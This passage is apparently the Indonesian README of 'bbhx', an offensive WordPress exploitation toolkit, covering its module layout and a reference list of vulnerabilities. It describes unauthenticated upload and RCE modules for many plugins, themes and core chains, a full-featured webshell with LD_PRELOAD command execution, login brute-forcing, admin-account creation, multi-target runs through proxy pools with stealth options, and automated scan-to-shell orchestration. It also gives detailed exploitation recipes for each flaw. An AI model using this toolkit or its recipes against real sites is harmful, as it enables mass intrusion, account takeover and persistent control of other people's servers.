| `ics-calendar` | ≤ 12.3.2 | belum ada (fixed 12.4.0) | `POST admin-ajax.php` `r34ics_ajax` (nopriv) + `js_args[args][...]` → key invalid lolos + `extract()` → args mentah (title/url/view/limitdays) = feed ICS external/SSRF + konten attacker; `print+ajax_key` nimpa opsi `r34ics_ajax_args_<hex>` (bukan RCE) |
| `flozen-theme` (tema) | ≤ 1.5.0 (fixed 1.5.1) | CVE-2025-49071 | NasaTheme Flozen: `admin-ajax` `action=wp_handle_upload` + `zip_packet_font` → ZIP diekstrak ke `uploads/nasa-custom-fonts/<nama arsip>/` = upload PHP unauth |
| `zella-theme` (tema) | ≤ 2.6.2 (fixed 2.6.3) | CVE-2026-75873 | NasaTheme Zella: font upload action tanpa capability/nonce → ZIP diekstrak ke `uploads/nasa-custom-fonts/<nama arsip>/` = RCE unauth |

---

## Struktur file

Sejak **v2.5.0** koden di-split (sebelumnya monolith `bbhx.php` ~2567 baris):

```
bbhx/
├─ bbhx.py             # hybrid (opsional): launcher Python — banner + menu interaktif lane, lalu exec engine PHP (BBHX_NO_BANNER=1)
├─ bbhxlib/            # hybrid (opsional): core.py (tema output), menu.py (port lib/menu.php + opsi lanjutan HTTP), doctor.py (cek kesehatan), swarm.py (multi-target paralel + proxy pool + resume), tty.py (terminal interaktif lewat HTTP shell v4), report.py (laporan HTML mandiri dari JSONL/JSON, redaksi rahasia), __init__.py - stdlib-only
├─ tools/
│  └─ hybrid_regression.py  # regression hybrid lintas-OS: selftest, doctor, JSON, dummy proxy/stealth, menu pipe, swarm, post-exploit, tty
├─ docs/
│  └─ IDEAS.md         # daftar ide pengembangan "biar galak" + status
├─ bbhx.php            # entry: globals + require lib/*.php + parse args + lane token (wp|php2shell) + menu interaktif + dispatch
├─ lib/
│  ├─ core.php         # helper, tema output blood & neon (banner skull, kotak alert, col 256), class Http, state/verify, page helper
│  ├─ menu.php         # UI lane: lane info + wp actions, resolve token lane, prompt + helper proof php2shell, menu interaktif (wp / php2shell)
│  ├─ shell.php        # payload bbhx shell v4 (exec+pcntl/ffi/com/ld_preload, file manager, DB/dump, PHP eval, aksi WP lengkap, panel ber-kunci + tab WordPress) + shell_key/shell_stamp + shell_ldpreload_b64 + shell_url_action + builder zip + editor snippet
│  ├─ shell-ldpreload.c    # sumber .so LD_PRELOAD (constructor fork+execl /bin/sh -c BBHX_CMD, output ke BBHX_OUT)
│  ├─ shell-ldpreload.b64  # blob .so (gzip+base64, di-embed ke payload lewat placeholder __BBHX_LDP__)
│  ├─ recon.php        # recon WP + vuln_db + vuln_hits + probe plugin/theme/user/uploads
│  ├─ auth.php         # brute login (xmlrpc multicall / wp-login) + wp_login
│  ├─ mod-basic.php    # modul unauth: wp-file-manager, wp-symposium, simple-file-list, revslider
│  ├─ mod-pe.php       # modul unauth: PRO Elements / Elementor Pro (CVE-2026-32475)
│  ├─ mod-forms.php    # modul unauth: Forminator, Ninja Forms File Uploads, ACF Extended
│  ├─ mod-tec.php      # modul unauth: The Events Calendar (CVE-2026-78006/78159)
│  ├─ mod-activitypub.php # modul unauth: ActivityPub (CVE-2026-131965) emoji cache upload + payload server
│  ├─ mod-gravityforms.php # modul unauth: Gravity Forms (CVE-2026-19513/121566/118130) form File Upload -> polyglot/php + copy_post_image .php -> media dir
│  ├─ mod-wprocket.php # modul unauth: WP Rocket (CVE-2026-125812) beacon font + payload server TLS
│  ├─ mod-locateandfilter.php # modul unauth: LocateAndFilter (CVE-2026-116625) cache-preview.json include -> tulis shell (Linux)
│  ├─ mod-icscalendar.php # modul info/exploit unauth: ICS Calendar <= 12.3.2 AJAX args injection + opsi (bukan shell)
│  ├─ mod-nasa-fonts.php # modul unauth lane tema: Flozen (CVE-2025-49071) / Zella (CVE-2026-75873) wp_handle_upload + zip_packet_font -> unzip uploads/nasa-custom-fonts
│  ├─ auto.php         # orkestrasi FULL AUTO: cmd_auto (scan -> plan -> inject -> info -> cmd), auto_plan, filter --only/--skip
│  ├─ mod-wp2shell.php # modul core unauth: WP2Shell (CVE-2026-63030 + CVE-2026-60137) REST batch desync + SQLi -> admin baru
│  ├─ mod-stack.php    # lane core/PHP/server: fingerprint + DB CVE stack (read-only)
│  ├─ mod-php2shell.php # modul core unauth: php2shell (CVE-2026-109618/109619) chain pure 9bie A1/B1/A2/B2 -> zif_system
│  ├─ login.php        # strategi pasca-login: REST media, plugin zip, theme/plugin editor
│  ├─ acquire.php      # orchestrator acquire_shell()
│  └─ commands.php     # action CLI: scan/vuln/enum/brute/shell/cmd/panel/info/ls/pull/push/sql/dump/wpadmin/wpusers/wpuserdel/wpplugins/wpplugin/wpthemes/wpposts/wppost/wpconfig/wpcli/upgrade/ics/hfe/stack/php2shell/auto/exploit/selftest
└─ README.md           # dokumentasi ini
```

Semua function tetap **global** (gak ada namespace/class baru kecuali `Http`); `bbhx.php` me-require semua module berurutan dulu baru main. Tambah modul baru = bikin `lib/mod-<nama>.php` + daftar fungsi di situ + satu baris `require` di `bbhx.php` + entri di `vuln_db()` + blok di `acquire_shell()` + cek di `cmd_selftest()`.

---

## Referensi

- CVE-2020-25213 — WordPress File Manager (wp-file-manager) unauthenticated elFinder upload
- CVE-2020-36847 — Simple File List ≤ 4.2.2 unauthenticated RCE (upload `.png` → rename `.php`); Metasploit `wp_simple_file_list_rce`
- CVE-2014-9735 — Slider Revolution (revslider) < 3.0.96 missing authorization → arbitrary file upload via `update_plugin`; Metasploit `wp_revslider_upload_execute`, EDB-35385
- CVE-2014-10021 — WP Symposium ≤ 14.11 `UploadHandler.php` unrestricted file upload; EDB-35543
- CVE-2017-5487 — WordPress ≤ 4.7.1 REST API content injection
- CVE-2026-32475 — Elementor Pro / PRO Elements ≤ 4.2.1 `modules/forms/fields/upload.php` `validation()` pakai `return` (bukan `continue`) saat field upload non-required ketemu file kosong (`UPLOAD_ERR_NO_FILE`) → file payload berikutnya lolos validasi; PoC/Nuclei: `CVE-2026-32475.yaml`, Patchstack (timing brute-force nama file), Wordfence
- CVE-2026-15748 — Forminator ≤ 1.56.1 custom form: forged Select record (`return=1`, `field_type=upload`, `field_array[additional-type]=ph(p)|text/x-php`) → unauth upload `.php` (fixed 1.56.2)
- CVE-2026-0740 — Ninja Forms File Uploads ≤ 3.3.26: parameter POST `image_jpg` (slug nama file `image.jpg`) dipakai mentah sbg nama file tujuan `move_uploaded_file()` → traversal `.php` (≤ 3.3.24), `.phtml`/`.pht` di `uploads/ninja-forms/tmp/` (3.3.25/3.3.26); fixed 3.3.27; blog Lexfo/Ambionics `blog.lexfo.fr/ninja-forms-uploads_rce.html`, GHSA-v8wq-rjpf-669f
- CVE-2025-13486 — ACF Extended 0.9.0.5 – 0.9.1.1: `acfe_module_form_front_render::prepare_form()` manggil `call_user_func_array($form['render'], array($form))` dari input `form[render]` di AJAX nopriv `acfe/form/render_form_ajax` → `wp_insert_user` bikin admin; fixed 0.9.2; Wordfence advisory (`wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/acf-extended/...unauthenticated-remote-code-execution-in-prepare-form`), Metasploit `wp_acf_extended_rce.rb` (CERT.PL / Marcin Dudek)
- CVE-2026-78006 — The Events Calendar ≤ 6.17.4: object injection di `is_safe_widget_instance()` (guard `@unserialize(..., allowed_classes=false)` + `contains_object()` bisa di-bypass pakai ekor invalid; `enable_rendering_widget_copied()` forge `wp_hash` integrity) → gadget `Lazy_Post_Collection::__unserialize()` → `custom_unserialize()` → `array_map(callback, ids)` = RCE; fixed 6.17.4.1; Wordfence Argus (Chloe Chamberland), blog `wordfence.com/blog/2026/09/wordfence-argus-identifies-two-critical-unauthenticated-vulnerability-chains-leading-to-remote-code-execution-in-the-events-calendar-plugin`
- CVE-2026-78159 — The Events Calendar ≤ 6.17.3: code injection via widget `classes` map — `Element_Classes::parse_array()` manggil value string yang `is_callable()` (gak dibatasi Closure) → `wp_update_user` reset admin; fixed 6.17.3.1; delivery lewat komentar `wp:legacy-widget` + moderation preview (`do_blocks()` atas HTML komentar di template V2 single-event); PoC: `github.com/abraxas/CVE-2026-78159`, GHSA-9c57-9fxg-8x9j
- CVE-2026-131965 — ActivityPub 8.0.0 – 9.4.3: remote media cache gak tervalidasi pas nge-render komentar — unauthenticated arbitrary file upload (CWE-434); fixed 9.4.4 (`OUTPUT_FORMATS` jpg/png + lookup cuma nama format output); PoC wpscan (vizz77, University of Turin; WPVDB `bceac166-f8df-4afb-8ddf-a5e372d51b44`): serve broken-but-valid WebP + PHP di ekor dgn `Content-Disposition: filename=<251 'a'>.php` → rename `.webp` 256 char gagal → `.php` nyangkut di `uploads/activitypub/emoji/<domain>/`; CVSS 9.8 (CISA-ADP), Wordfence 8.1
- CVE-2026-19513 — Gravity Forms ≤ 3.2.1: form File Upload / multifile unauth nulis file ke `uploads/gravity_forms/<form>-<wp_hash>/` (tmp async / `<y>/<m>` sync) dengan nama asli attacker + isi attacker; fixed 3.2.2 (gate `wp_check_filetype` / validasi chunk untuk tipe file gak didukung; `.php` dkk ditolak kecuali site nambah `upload_mimes`)
- CVE-2026-121566 — Gravity Forms ≤ 3.2.2 (fixed 3.2.3; Wordfence CVSS 9.8, Tin Pham/Hao Ngo): unauth RCE via `copy_post_image` — form post dgn field **post_image**; `create_post`→`media_handle_upload`→`copy_post_image` nge-copy file URL post_image ke `wp_upload_dir()` (`uploads/<Y>/<M>/`) pake `wp_basename($url)` **tanpa validasi ekstensi/kon canonicalization** → `.php` mendarat + dieksekusi. Prasyarat: REST API v1 enabled + **default key** (`public=substr(wp_hash(site_url),0,10)`, `private=substr(wp_hash(admin_email),0,15)`) + **oracle `wp_hash()`** via admin-ajax `gform_submit_form` (nopriv, `state_<form>.url`) + form post publik. Peneliti: Tin Pham (TF1T), Hao Ngo
- CVE-2026-118130 — Gravity Forms ≤ 3.2.1 (fix sebenarnya **3.2.2**; advisory Wordfence/CVE record nyebut ≤ 3.2.2 fixed 3.2.3, kemungkinan off-by-one — diff 3.2.1→3.2.2 mengubah `clean_extensions()`/`match_file_extension()`/`upload_tmp_file()`/`upload_submission_tmp_files()`/`is_invalid_file()`/`check_type_and_ext()`; 3.2.2→3.2.3.1→3.3.0 tidak menyentuh fungsi upload; diverifikasi live: 3.2.1 RCE, 3.2.2 menolak payload sama; Wordfence CVSS 8.1 AC:H, Jonathan Dersch): unauth arbitrary file upload via `upload_tmp_file` — 3 cacat validasi ekstensi: (1) empty allow-list segment gak di-filter (mis. `allowedExtensions="jpg,"` → render `Accepted file types: jpg, ,`), (2) deny-list dicek ke **raw filename** sementara nama tersimpan dari `sanitize_file_name` (mismatch; payload `<base>.php?.`), (3) ngatur allow-list **mematikan cek MIME** sama sekali. Butuh precondition: empty segment di Allowed Extensions + field File Upload yang validasinya di-skip (visibility `hidden`, class `gfield_visibility_hidden`; field visible ditolak `is_invalid_file()`) + server gak block eksekusi `.php` di uploads (nginx / AllowOverride None). Modul: `gf_try_upload_tmp_file()` (lihat Catatan per modul).
- CVE-2026-125812 — WP Rocket ≤ 3.24.1: AJAX nopriv `rocket_beacon` nyimpen URL `preload_fonts` dari attacker → Host Fonts Locally download CSS + font dari server attacker dan nulis file ngikut path + ekstensi URL apa adanya (`.php`) → unauth RCE; fixed 3.24.2
- CVE-2026-116625 — LocateAndFilter ≤ 1.7.1: nonce check di `admin/partials/locate-and-filter-preview.php` + AJAX nopriv `getMarkers` dikomentari; marker `locate-anything-marker-symbol` (PHP) ketulis mentah lewat `wp_json_encode` ke `wp-content/uploads/locateandfilter-cache/cache-preview.json` lalu `get_local_file_contents()` nge-`include` file itu → RCE unauth 2 POST (Linux; plugin ditutup di wp.org 2026-12-04, belum ada patch); PoC: `github.com/YongSheng109/CVE-2026-116625`, GHSA-hgfm-7jv9-9698
- ICS Calendar ≤ 12.3.2 (fixed 12.4.0, rilis 2026-12-31, **belum ada CVE publik**) — patch-diff 12.3.2 vs 12.4.0: `r34ics-ajax.php` loop sanitasi pakai `continue` (key invalid `args` gak di-unset) + `class-r34ics.php:display_calendar()` `extract($args)` setelah merge → args mentah attacker (title/url/view/limitdays) lewat `POST admin-ajax.php action=r34ics_ajax` nopriv; `_ajax_container_attributes()` `print`+`ajax_key` → `update_option('r34ics_ajax_args_<hex>')`; 12.4.0: unset key invalid, `ctype_xdigit`, limit panjang/node, `is_scalar`, extract setelah validasi. Changelog 12.4.0: "Refactored `r34ics_ajax()` with additional data security and validation logic"
- CVE-2026-63030 — WordPress core 6.9.0–6.9.4 / 7.0.0–7.0.1: REST batch route confusion (`POST /batch/v1` nested + primer `///` bikin outer POST `/wp/v2/posts` ke-desync ke handler `/batch/v1` → inner GET `/wp/v2/widgets` / `/wp/v2/users` `author_exclude` ke-desync ke handler posts collection); fixed 6.9.5 / 7.0.2
- CVE-2026-60137 — WordPress core 6.8.0–6.8.5 / 6.9.0–6.9.4 / 7.0.0–7.0.1: SQL injection `author__not_in` via parameter REST `author_exclude` (skalar masuk mentah); digabung dengan CVE-2026-63030 jadi rantai **wp2shell** pre-auth RCE (UNION 23 kolom `wp_posts` → forged `WP_Post` + object cache poisoning → changeset customizer publish → `parse_request` re-entry admin → `POST /wp/v2/users`); port dari Metasploit `modules/exploits/multi/http/wp_batch_desync_rce.rb`
- CVE-2025-49071 — Flozen (NasaTheme) ≤ 1.5.0, fixed 1.5.1: AJAX nopriv `action=wp_handle_upload` + multipart `zip_packet_font=@payload.zip` di `flozen_add_new_custom_font()` → ZIP diekstrak ke `wp-content/uploads/nasa-custom-fonts/<nama arsip sebelum titik pertama>/` tanpa filter ekstensi = unauth arbitrary file upload / RCE (CVSS 10.0); PoC `github.com/xShadow-Here/...` (`shadow.py`) + intelseclab; advisory WPScan; tema premium (gak di wp.org)
- CVE-2026-75873 — Zella (NasaTheme) ≤ 2.6.2, fixed 2.6.3: font upload action tanpa capability/nonce — `POST wp-admin/admin-ajax.php` `action=wp_handle_upload` + `zip_packet_font` (content-type `application/zip`/`application/x-zip-compressed`/`multipart/x-zip`/`application/x-compressed`) → ZIP diekstrak ke `uploads/nasa-custom-fonts/<nama arsip sebelum titik pertama>/` = RCE unauth (butuh single-site / zip diizinkan); PoC WPScan `wpscan.com/vulnerability/15b8a6cb-f89c-4d4d-9812-441e822c647f/`; tema premium (gak di wp.org)
